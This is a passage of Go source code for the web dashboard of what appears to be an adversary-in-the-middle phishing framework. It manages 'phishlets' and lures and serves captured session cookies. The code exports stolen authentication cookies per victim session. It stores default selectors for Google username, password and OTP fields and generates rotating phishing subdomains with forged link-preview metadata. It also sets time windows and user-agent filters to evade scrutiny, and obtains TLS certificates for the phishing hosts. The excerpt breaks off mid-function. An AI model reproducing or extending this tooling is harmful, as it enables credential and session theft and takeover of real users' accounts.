	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid session id")
		return
	}
	s, err := ds.db.GetSessionById(id)
	if err != nil {
		jsonErr(w, 404, "session not found")
		return
	}
	if !ds.inScope(r, s) {
		jsonErr(w, 404, "session not found")
		return
	}
	payload := ds.cookiePayloadForSession(s, nil)
	if payload == nil {
		jsonErr(w, 404, "session not found")
		return
	}
	if strings.EqualFold(s.Phishlet, "dynamic") {
		ds.attachProviderStorage(payload, strings.TrimSpace(s.Custom["bitm_token"]), true)
	}
	writeJSON(w, 200, payload)
}

func (ds *DashboardServer) handleBitmLinkCookies(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimSpace(r.PathValue("token"))
	if token == "" || ds.db == nil {
		jsonErr(w, 404, "capture link not found")
		return
	}
	link, err := ds.db.GetBitmLink(token)
	if err != nil || link == nil {
		jsonErr(w, 404, "capture link not found")
		return
	}
	if !ds.bitmLinkInScope(r, link) {
		jsonErr(w, 404, "capture link not found")
		return
	}
	var s *database.Session
	if link.SessionDbId > 0 {
		if row, err := ds.db.GetSessionById(link.SessionDbId); err == nil {
			s = row
		}
	}
	if s == nil && link.SessionId != "" {
		if row, err := ds.db.GetSessionBySid(link.SessionId); err == nil {
			s = row
		}
	}
	var payload map[string]interface{}
	if s != nil {
		payload = ds.cookiePayloadForSession(s, link)
	}
	if payload == nil || payload["count"].(int) == 0 {
		payload = ds.cookiePayloadForLink(link)
	}
	if payload == nil || payload["count"].(int) == 0 {
		jsonErr(w, 404, "live link has no saved cookies")
		return
	}
	if payload["target_url"] == "" {
		payload["target_url"] = ds.sessionTargetURL(s)
	}
	isDynamic := strings.EqualFold(link.Kind, "dynamic") || strings.EqualFold(link.Phishlet, "dynamic")
	ds.attachProviderStorage(payload, link.Token, isDynamic)
	writeJSON(w, 200, payload)
}

// ===========================================================================
// phishlets
// ===========================================================================

func (ds *DashboardServer) phishletDTO(name string, pl *Phishlet) map[string]interface{} {
	hostname, _ := ds.cfg.GetSiteDomain(name)
	unauth, _ := ds.cfg.GetSiteUnauthUrl(name)
	hosts := []string{}
	if hostname != "" {
		for _, h := range pl.GetPhishHosts(false) {
			hosts = append(hosts, h)
		}
	}
	return map[string]interface{}{
		"name":         name,
		"author":       pl.Author,
		"filename":     filepath.Base(pl.Path),
		"template":     pl.isTemplate,
		"parent":       pl.ParentName,
		"enabled":      ds.cfg.IsSiteEnabled(name),
		"bitm":         pl.Bitm,
		"hidden":       ds.cfg.IsSiteHidden(name),
		"hostname":     hostname,
		"unauth_url":   unauth,
		"landing_host": func() string { h := pl.GetLandingPhishHost(); return h }(),
		"login_host":   pl.login.domain,
		"hosts":        hosts,
	}
}

func (ds *DashboardServer) handlePhishlets(w http.ResponseWriter, r *http.Request) {
	_, allowed, restricted := ds.phishletScopeFromRequest(r)
	out := []map[string]interface{}{}
	for _, name := range ds.cfg.GetPhishletNames() {
		if restricted && !allowed[name] {
			continue
		}
		pl, err := ds.cfg.GetPhishlet(name)
		if err != nil {
			continue
		}
		out = append(out, ds.phishletDTO(name, pl))
	}
	sort.Slice(out, func(i, j int) bool { return out[i]["name"].(string) < out[j]["name"].(string) })
	writeJSON(w, 200, map[string]interface{}{"phishlets": out})
}

func (ds *DashboardServer) handlePhishletEnable(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if pl.isTemplate {
		jsonErr(w, 400, "phishlet is a template - create a child phishlet first")
		return
	}
	if err := ds.cfg.SetSiteEnabled(name); err != nil {
		ds.cfg.SetSiteDisabled(name)
		jsonErr(w, 400, err.Error())
		return
	}
	ds.manageCerts(false)
	writeJSON(w, 200, ds.phishletDTO(name, pl))
}

func (ds *DashboardServer) handlePhishletDisable(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	if err := ds.cfg.SetSiteDisabled(name); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	ds.manageCerts(false)
	writeJSON(w, 200, map[string]string{"status": "disabled"})
}

func (ds *DashboardServer) handlePhishletHide(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	var payload struct {
		Hidden bool `json:"hidden"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if err := ds.cfg.SetSiteHidden(name, payload.Hidden); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	writeJSON(w, 200, map[string]interface{}{"hidden": payload.Hidden})
}

func (ds *DashboardServer) handlePhishletHostname(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	var payload struct {
		Hostname string `json:"hostname"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if _, err := ds.cfg.GetPhishlet(name); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if ok := ds.cfg.SetSiteHostname(name, payload.Hostname); ok {
		ds.cfg.SetSiteDisabled(name)
		ds.manageCerts(false)
	} else {
		jsonErr(w, 400, "could not set hostname")
		return
	}
	pl, _ := ds.cfg.GetPhishlet(name)
	writeJSON(w, 200, ds.phishletDTO(name, pl))
}

func (ds *DashboardServer) handlePhishletUnauthURL(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	var payload struct {
		URL string `json:"url"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if _, err := ds.cfg.GetPhishlet(name); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	ds.cfg.SetSiteUnauthUrl(name, payload.URL)
	writeJSON(w, 200, map[string]string{"unauth_url": payload.URL})
}

func (ds *DashboardServer) handlePhishletReload(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if pl.ParentName != "" {
		jsonErr(w, 400, "cannot reload child phishlet - reload its parent instead")
		return
	}
	newPl, err := NewPhishlet(name, pl.Path, nil, ds.cfg)
	if err != nil {
		jsonErr(w, 400, "failed to parse phishlet YAML: "+err.Error())
		return
	}
	if err := ds.cfg.ReloadPhishlet(name, newPl); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	if ds.cfg.IsSiteEnabled(name) {
		ds.cfg.refreshActiveHostnames()
		ds.manageCerts(false)
	}
	writeJSON(w, 200, ds.phishletDTO(name, newPl))
}

func (ds *DashboardServer) handlePhishletsRefresh(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	pDir := ds.cfg.GetPhishletsDir()
	files, scanWarnings, err := ScanPhishletsDir(pDir)
	if err != nil {
		jsonErr(w, 500, "cannot read phishlets directory: "+err.Error())
		return
	}
	for _, w := range scanWarnings {
		log.Warning("phishlets: %s", w)
	}
	added, refreshed := []string{}, []string{}
	reloadedEnabled := false
	for _, f := range files {
		name := f.Site
		existing, lookupErr := ds.cfg.GetPhishlet(name)
		if lookupErr == nil && existing.ParentName != "" {
			continue
		}
		newPl, parseErr := NewPhishlet(name, f.Path, nil, ds.cfg)
		if parseErr != nil {
			log.Error("refresh: failed to parse '%s': %v", filepath.Base(f.Path), parseErr)
			continue
		}
		for _, w := range newPl.DuplicatePhishSubs() {
			log.Warning("phishlet '%s': %s", name, w)
		}
		if lookupErr != nil {
			ds.cfg.AddPhishlet(name, newPl)
			added = append(added, name)
		} else {
			if err := ds.cfg.ReloadPhishlet(name, newPl); err != nil {
				continue
			}
			refreshed = append(refreshed, name)
		}
		if ds.cfg.IsSiteEnabled(name) {
			reloadedEnabled = true
		}
	}
	if reloadedEnabled {
		ds.cfg.refreshActiveHostnames()
		ds.manageCerts(false)
	}
	writeJSON(w, 200, map[string]interface{}{"added": added, "refreshed": refreshed})
}

func (ds *DashboardServer) handlePhishletYAML(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	data, err := os.ReadFile(pl.Path)
	if err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"name": name, "yaml": string(data)})
}

// bitmProfileDTO returns the BitM provider profile declared in the phishlet,
// plus the Google-shaped defaults so the editor can show what an empty field
// falls back to.
func (ds *DashboardServer) bitmProfileDTO(pl *Phishlet) map[string]interface{} {
	sels := map[string][]string{}
	for _, k := range []string{"user", "pass", "next", "otp"} {
		if v := pl.bitmSelectors[k]; len(v) > 0 {
			sels[k] = append([]string(nil), v...)
		}
	}
	auto := []map[string]interface{}{}
	for _, r := range pl.bitmAuto {
		item := map[string]interface{}{"delay": r.Delay}
		if r.Text != nil {
			item["text"] = strings.TrimPrefix(r.Text.String(), "(?i)")
		}
		if r.URL != nil {
			item["url"] = strings.TrimPrefix(r.URL.String(), "(?i)")
		}
		if r.Click != nil {
			item["click"] = strings.TrimPrefix(r.Click.String(), "(?i)")
		}
		auto = append(auto, item)
	}
	defaults := map[string][]string{
		"user": {"#identifierId", "input[type=email]"},
		"pass": {"input[type=password]"},
		"next": {"#identifierNext", "#passwordNext"},
		"otp":  {"input[name=otp]", "input[type=tel][maxlength='6']"},
	}
	return map[string]interface{}{
		"bitm":           pl.Bitm,
		"selectors":      sels,
		"defaults":       defaults,
		"cookie_urls":    append([]string{}, pl.bitmCookieURLs...),
		"auth_cookies":   append([]string{}, pl.bitmAuthCookies...),
		"cookie_domains": append([]string{}, pl.bitmCookieDomains...),
		"auto":           auto,
		"done_url":       pl.bitmDoneURL,
		"cast":           pl.bitmCast,
	}
}

func (ds *DashboardServer) handlePhishletBitmGet(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	writeJSON(w, 200, ds.bitmProfileDTO(pl))
}

type bitmProfileSave struct {
	Bitm          bool                `json:"bitm"`
	Selectors     map[string][]string `json:"selectors"`
	CookieURLs    []string            `json:"cookie_urls"`
	AuthCookies   []string            `json:"auth_cookies"`
	CookieDomains []string            `json:"cookie_domains"`
	Auto          []struct {
		Text  string `json:"text"`
		URL   string `json:"url"`
		Click string `json:"click"`
		Delay int    `json:"delay"`
	} `json:"auto"`
	DoneURL string `json:"done_url"`
	Cast    bool   `json:"cast"`
}

func yamlMapSet(ms yaml.MapSlice, key string, val interface{}) yaml.MapSlice {
	for i := range ms {
		if fmt.Sprint(ms[i].Key) == key {
			if val == nil {
				return append(ms[:i], ms[i+1:]...)
			}
			ms[i].Value = val
			return ms
		}
	}
	if val == nil {
		return ms
	}
	return append(ms, yaml.MapItem{Key: key, Value: val})
}

// savePhishletYAML validates YAML by parsing it into a temporary file, then
// swaps it in and reloads the phishlet. Parse errors come back to the caller
// verbatim so the editor can show the engine's own message.
func (ds *DashboardServer) savePhishletYAML(name string, pl *Phishlet, data []byte) (*Phishlet, error) {
	if strings.TrimSpace(string(data)) == "" {
		return nil, fmt.Errorf("YAML is empty")
	}
	tmp := pl.Path + ".tmp"
	if err := os.WriteFile(tmp, data, 0o644); err != nil {
		return nil, err
	}
	newPl, err := NewPhishlet(name, tmp, nil, ds.cfg)
	if err != nil {
		_ = os.Remove(tmp)
		return nil, fmt.Errorf("failed to parse phishlet YAML: %v", err)
	}
	if err := os.Rename(tmp, pl.Path); err != nil {
		_ = os.Remove(tmp)
		return nil, err
	}
	newPl.Path = pl.Path
	if err := ds.cfg.ReloadPhishlet(name, newPl); err != nil {
		return nil, err
	}
	if ds.cfg.IsSiteEnabled(name) {
		ds.cfg.refreshActiveHostnames()
		ds.manageCerts(false)
	}
	return newPl, nil
}

func (ds *DashboardServer) handlePhishletYAMLSave(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if pl.ParentName != "" {
		jsonErr(w, 400, "cannot edit a child phishlet - edit its parent instead")
		return
	}
	var payload struct {
		YAML string `json:"yaml"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	newPl, err := ds.savePhishletYAML(name, pl, []byte(payload.YAML))
	if err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]interface{}{
		"name": name, "yaml": payload.YAML, "phishlet": ds.phishletDTO(name, newPl),
		"bitm": ds.bitmProfileDTO(newPl),
	})
}

func (ds *DashboardServer) handlePhishletBitmSet(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if pl.ParentName != "" {
		jsonErr(w, 400, "cannot edit a child phishlet - edit its parent instead")
		return
	}
	var in bitmProfileSave
	if err := readJSON(r, &in); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	// validate regexes and URLs before touching the file
	checkRe := func(s string) error {
		if strings.TrimSpace(s) == "" {
			return nil
		}
		_, err := regexp.Compile("(?i)" + s)
		return err
	}
	for i, a := range in.Auto {
		if strings.TrimSpace(a.Click) == "" {
			jsonErr(w, 400, fmt.Sprintf("auto rule %d: click pattern is required", i+1))
			return
		}
		if strings.TrimSpace(a.Text) == "" && strings.TrimSpace(a.URL) == "" {
			jsonErr(w, 400, fmt.Sprintf("auto rule %d: text or url pattern is required", i+1))
			return
		}
		for label, pat := range map[string]string{"text": a.Text, "url": a.URL, "click": a.Click} {
			if err := checkRe(pat); err != nil {
				jsonErr(w, 400, fmt.Sprintf("auto rule %d: invalid %s regex: %v", i+1, label, err))
				return
			}
		}
	}
	if u := strings.TrimSpace(in.DoneURL); u != "" && !strings.HasPrefix(u, "http://") && !strings.HasPrefix(u, "https://") {
		jsonErr(w, 400, "done url must start with http:// or https://")
		return
	}
	raw, err := os.ReadFile(pl.Path)
	if err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	var doc yaml.MapSlice
	if err := yaml.Unmarshal(raw, &doc); err != nil {
		jsonErr(w, 400, "phishlet YAML is not valid: "+err.Error())
		return
	}
	doc = yamlMapSet(doc, "bitm", in.Bitm)
	sel := yaml.MapSlice{}
	for _, k := range []string{"user", "pass", "next", "otp"} {
		vals := cleanStrings(in.Selectors[k])
		if len(vals) > 0 {
			sel = append(sel, yaml.MapItem{Key: k, Value: vals})
		}
	}
	if len(sel) > 0 {
		doc = yamlMapSet(doc, "bitm_selectors", sel)
	} else {
		doc = yamlMapSet(doc, "bitm_selectors", nil)
	}
	setList := func(key string, vals []string) {
		vals = cleanStrings(vals)
		if len(vals) > 0 {
			doc = yamlMapSet(doc, key, vals)
		} else {
			doc = yamlMapSet(doc, key, nil)
		}
	}
	setList("bitm_cookie_urls", in.CookieURLs)
	setList("bitm_auth_cookies", in.AuthCookies)
	setList("bitm_cookie_domains", in.CookieDomains)
	auto := []yaml.MapSlice{}
	for _, a := range in.Auto {
		rule := yaml.MapSlice{}
		if strings.TrimSpace(a.Text) != "" {
			rule = append(rule, yaml.MapItem{Key: "text", Value: strings.TrimSpace(a.Text)})
		}
		if strings.TrimSpace(a.URL) != "" {
			rule = append(rule, yaml.MapItem{Key: "url", Value: strings.TrimSpace(a.URL)})
		}
		rule = append(rule, yaml.MapItem{Key: "click", Value: strings.TrimSpace(a.Click)})
		d := a.Delay
		if d <= 0 {
			d = 600
		}
		rule = append(rule, yaml.MapItem{Key: "delay", Value: d})
		auto = append(auto, rule)
	}
	if len(auto) > 0 {
		doc = yamlMapSet(doc, "bitm_auto", auto)
	} else {
		doc = yamlMapSet(doc, "bitm_auto", nil)
	}
	done := strings.TrimSpace(in.DoneURL)
	if done != "" {
		doc = yamlMapSet(doc, "bitm_done_url", done)
	} else {
		doc = yamlMapSet(doc, "bitm_done_url", nil)
	}
	if in.Cast {
		doc = yamlMapSet(doc, "bitm_cast", true)
	} else {
		doc = yamlMapSet(doc, "bitm_cast", nil)
	}
	out, err := yaml.Marshal(doc)
	if err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	newPl, err := ds.savePhishletYAML(name, pl, out)
	if err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]interface{}{
		"bitm": ds.bitmProfileDTO(newPl), "phishlet": ds.phishletDTO(name, newPl),
	})
}

func (ds *DashboardServer) handlePhishletHosts(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	pl, err := ds.cfg.GetPhishlet(name)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	ip := ds.cfg.GetServerExternalIP()
	recs := []map[string]string{}
	for _, h := range pl.GetPhishHosts(false) {
		recs = append(recs, map[string]string{"type": "A", "name": h, "value": ip})
	}
	writeJSON(w, 200, map[string]interface{}{"records": recs, "server_ip": ip, "wildcard": ds.baseDomain() != ""})
}

func (ds *DashboardServer) manageCerts(verbose bool) {
	if ds.crtDb == nil || ds.hp == nil {
		return
	}
	if ds.hp.developer {
		return
	}
	if ds.cfg.IsAutocertEnabled() {
		hosts := ds.cfg.GetActiveHostnames("")
		var acmeHosts []string
		for _, h := range hosts {
			if !ds.crtDb.IsWildcardCovered(h) {
				acmeHosts = append(acmeHosts, h)
			}
		}
		if err := ds.crtDb.setManagedSync(acmeHosts, 60*time.Second); err != nil {
			log.Error("failed to set up TLS certificates: %s", err)
		}
	} else {
		if err := ds.crtDb.setUnmanagedSync(verbose); err != nil {
			log.Error("failed to set up TLS certificates: %s", err)
		}
	}
}

// ===========================================================================
// lures
// ===========================================================================

func (ds *DashboardServer) lureDTO(i int, l *Lure) map[string]interface{} {
	link := ""
	if pl, err := ds.cfg.GetPhishlet(l.Phishlet); err == nil {
		if l.Hostname != "" {
			link = "https://" + l.Hostname + l.Path
		} else if u, err := pl.GetLureUrl(l.Path); err == nil {
			link = u
		}
	}
	paused := l.PausedUntil > 0 && time.Unix(l.PausedUntil, 0).After(time.Now())
	active := true
	if l.ActiveHours != "" || l.ActiveDays != "" {
		active = isLureActiveNow(l)
	}
	return map[string]interface{}{
		"id":              i,
		"phishlet":        l.Phishlet,
		"hostname":        l.Hostname,
		"path":            l.Path,
		"link":            link,
		"info":            l.Info,
		"redirect_url":    l.RedirectUrl,
		"redirector":      l.Redirector,
		"ua_filter":       l.UserAgentFilter,
		"active_hours":    l.ActiveHours,
		"active_days":     l.ActiveDays,
		"active_tz":       l.ActiveTZ,
		"login_prompt":    l.LoginPrompt,
		"view_user":       l.ViewUser,
		"view_pass":       l.ViewPass,
		"og_title":        l.OgTitle,
		"og_desc":         l.OgDescription,
		"og_image":        l.OgImageUrl,
		"og_url":          l.OgUrl,
		"auto_rotate":     l.AutoRotate,
		"rotate_interval": l.RotateInterval,
		"next_rotate":     l.NextRotate,
		"rotate_notify":   l.RotateNotify,
		"paused":          paused,
		"paused_until":    l.PausedUntil,
		"active":          active,
		"gateway": func() string {
			if l.AutoRotate {
				return "https://" + l.Hostname
			}
			return ""
		}(),
	}
}

func (ds *DashboardServer) handleLures(w http.ResponseWriter, r *http.Request) {
	_, allowed, restricted := ds.phishletScopeFromRequest(r)
	out := []map[string]interface{}{}
	for i, l := range ds.cfg.lures {
		if restricted && !allowed[l.Phishlet] {
			continue
		}
		dto := ds.lureDTO(i, l)
		if l.Id != "" {
			host, path := ds.lureLanding(l)
			dto["view_path"] = "/?" + ds.scopeQuery(l)
			dto["view_url"] = "https://" + host + path
		}
		out = append(out, dto)
	}
	writeJSON(w, 200, map[string]interface{}{"lures": out})
}

func (ds *DashboardServer) handleLureDetail(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	writeJSON(w, 200, ds.lureDTO(id, l))
}

func (ds *DashboardServer) handleLureCreate(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	var payload struct {
		Phishlet    string `json:"phishlet"`
		Subdomain   string `json:"subdomain"`
		Interval    string `json:"interval"`
		LoginPrompt string `json:"login_prompt"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if payload.LoginPrompt != "" && NormalizeLoginPrompt(payload.LoginPrompt) == "" {
		jsonErr(w, 400, "login_prompt must be off, login or select_account")
		return
	}
	prompt := NormalizeLoginPrompt(payload.LoginPrompt)
	if _, err := ds.cfg.GetPhishlet(payload.Phishlet); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	if payload.Subdomain == "" {
		l := &Lure{Path: "/" + GenRandomString(8), Phishlet: payload.Phishlet}
		ds.cfg.AddLure(payload.Phishlet, l)
		writeJSON(w, 200, map[string]interface{}{"id": len(ds.cfg.lures) - 1, "url": ds.lureDTO(len(ds.cfg.lures)-1, l)["link"]})
		return
	}
	subRe := regexp.MustCompile(`^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?$`)
	if !subRe.MatchString(payload.Subdomain) {
		jsonErr(w, 400, "invalid subdomain")
		return
	}
	bhost, ok := ds.cfg.GetSiteDomain(payload.Phishlet)
	if !ok || bhost == "" {
		jsonErr(w, 400, "no domain configured for phishlet - set a hostname first")
		return
	}
	hostname := payload.Subdomain + "." + bhost

	if payload.Interval != "" {
		d, err := ParseDurationString(payload.Interval)
		if err != nil || int64(d.Seconds()) < 60 {
			jsonErr(w, 400, "invalid interval (use e.g. 30m, 1h30m)")
			return
		}
		now := time.Now().Unix()
		l := &Lure{
			Path:           "/" + GenRandomString(8),
			Phishlet:       payload.Phishlet,
			Hostname:       hostname,
			LoginPrompt:    prompt,
			AutoRotate:     true,
			RotateInterval: int64(d.Seconds()),
			NextRotate:     now + int64(d.Seconds()),
			RotateNotify:   true,
		}
		ds.cfg.AddLure(payload.Phishlet, l)
		ds.cfg.refreshActiveHostnames()
		ds.manageCerts(false)
		writeJSON(w, 200, ds.lureDTO(len(ds.cfg.lures)-1, l))
		return
	}

	l := &Lure{Path: "/" + GenRandomString(8), Phishlet: payload.Phishlet, Hostname: hostname, LoginPrompt: prompt}
	ds.cfg.AddLure(payload.Phishlet, l)
	writeJSON(w, 200, ds.lureDTO(len(ds.cfg.lures)-1, l))
}

func (ds *DashboardServer) handleLureEdit(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	var payload struct {
		Field string `json:"field"`
		Value string `json:"value"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	val := payload.Value
	certRefresh := false
	switch payload.Field {
	case "hostname":
		if val != "" {
			val = strings.ToLower(val)
			if val != ds.cfg.general.Domain && !strings.HasSuffix(val, "."+ds.cfg.general.Domain) {
				jsonErr(w, 400, "lure hostname must end with the base domain")
				return
			}
			hostRe := regexp.MustCompile(`^(([a-zA-Z0-9]|[a-zA-Z0-9][a-zA-Z0-9\-]*[a-zA-Z0-9])\.)*([A-Za-z0-9]|[A-Za-z0-9][A-Za-z0-9\-]*[A-Za-z0-9])$`)
			if !hostRe.MatchString(val) {
				jsonErr(w, 400, "invalid hostname")
				return
			}
			l.Hostname = val
			certRefresh = true
		} else {
			l.Hostname = ""
		}
	case "path":
		if val != "" {
			if !strings.HasPrefix(val, "/") {
				val = "/" + val
			}
			l.Path = val
		} else {
			l.Path = "/"
		}
	case "redirect_url":
		if val != "" {
			u, err := url.Parse(val)
			if err != nil || !u.IsAbs() {
				jsonErr(w, 400, "redirect url must be absolute")
				return
			}
		}
		l.RedirectUrl = val
	case "phishlet":
		if _, err := ds.cfg.GetPhishlet(val); err != nil {
			jsonErr(w, 400, err.Error())
			return
		}
		l.Phishlet = val
	case "info":
		l.Info = val
	case "login_prompt":
		if val != "" && NormalizeLoginPrompt(val) == "" {
			jsonErr(w, 400, "login_prompt must be off, login or select_account (or empty to inherit)")
			return
		}
		l.LoginPrompt = NormalizeLoginPrompt(val)
	case "og_title":
		l.OgTitle = val
	case "og_desc":
		l.OgDescription = val
	case "og_image":
		l.OgImageUrl = val
	case "og_url":
		l.OgUrl = val
	case "redirector":
		if val != "" {
			p := val
			if !filepath.IsAbs(p) {
				p = filepath.Join(ds.cfg.GetRedirectorsDir(), val)
			}
			if _, err := os.Stat(p); os.IsNotExist(err) {
				jsonErr(w, 400, "redirector directory does not exist")
				return
			}
		}
		l.Redirector = val
	case "ua_filter":
		if val != "" {
			if _, err := regexp.Compile(val); err != nil {
				jsonErr(w, 400, err.Error())
				return
			}
		}
		l.UserAgentFilter = val
	case "active_hours":
		if val != "" {
			if !regexp.MustCompile(`^\d{2}:\d{2}-\d{2}:\d{2}$`).MatchString(val) {
				jsonErr(w, 400, "active_hours must be HH:MM-HH:MM")
				return
			}
		}
		l.ActiveHours = val
	case "active_days":
		if val != "" {
			valid := map[string]bool{"Mon": true, "Tue": true, "Wed": true, "Thu": true, "Fri": true, "Sat": true, "Sun": true}
			for _, d := range strings.Split(val, ",") {
				if !valid[strings.TrimSpace(d)] {
					jsonErr(w, 400, "invalid day: "+d)
					return
				}
			}
		}
		l.ActiveDays = val
	case "active_tz":
		if val != "" {
			if _, err := time.LoadLocation(val); err != nil {
				jsonErr(w, 400, "invalid timezone")
				return
			}
		}
		l.ActiveTZ = val
	case "view_user":
		l.ViewUser = strings.TrimSpace(val)
	case "view_pass":
		l.ViewPass = val
	default:
		jsonErr(w, 400, "unknown field: "+payload.Field)
		return
	}
	if err := ds.cfg.SetLure(id, l); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	if certRefresh {
		ds.cfg.refreshActiveHostnames()
		ds.manageCerts(false)
	}
	writeJSON(w, 200, ds.lureDTO(id, l))
}

func (ds *DashboardServer) handleLureClone(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	src, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	nl := *src
	nl.Path = "/" + GenRandomString(8)
	if nl.AutoRotate {
		now := time.Now().Unix()
		if nl.RotateInterval > 0 {
			nl.NextRotate = now + nl.RotateInterval
		} else {
			nl.NextRotate = now + 2700 + rand.Int63n(2700)
		}
	}
	ds.cfg.AddLure(nl.Phishlet, &nl)
	newId := len(ds.cfg.lures) - 1
	writeJSON(w, 200, ds.lureDTO(newId, &nl))
}

func (ds *DashboardServer) handleLureDelete(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	if _, err := ds.cfg.GetLure(id); err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	ds.cfg.DeleteLures([]int{id})
	writeJSON(w, 200, map[string]string{"status": "deleted"})
}

func (ds *DashboardServer) handleLurePause(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	var payload struct {
		Duration string `json:"duration"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	d, err := ParseDurationString(payload.Duration)
	if err != nil {
		jsonErr(w, 400, "invalid duration")
		return
	}
	l.PausedUntil = time.Now().Add(d).Unix()
	if err := ds.cfg.SetLure(id, l); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, ds.lureDTO(id, l))
}

func (ds *DashboardServer) handleLureUnpause(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	l.PausedUntil = 0
	if err := ds.cfg.SetLure(id, l); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, ds.lureDTO(id, l))
}

func (ds *DashboardServer) handleLureURL(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid lure id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	pl, err := ds.cfg.GetPhishlet(l.Phishlet)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	base := ""
	if l.Hostname != "" {
		base = "https://" + l.Hostname + l.Path
	} else if u, err := pl.GetLureUrl(l.Path); err == nil {
		base = u
	}
	params := url.Values{}
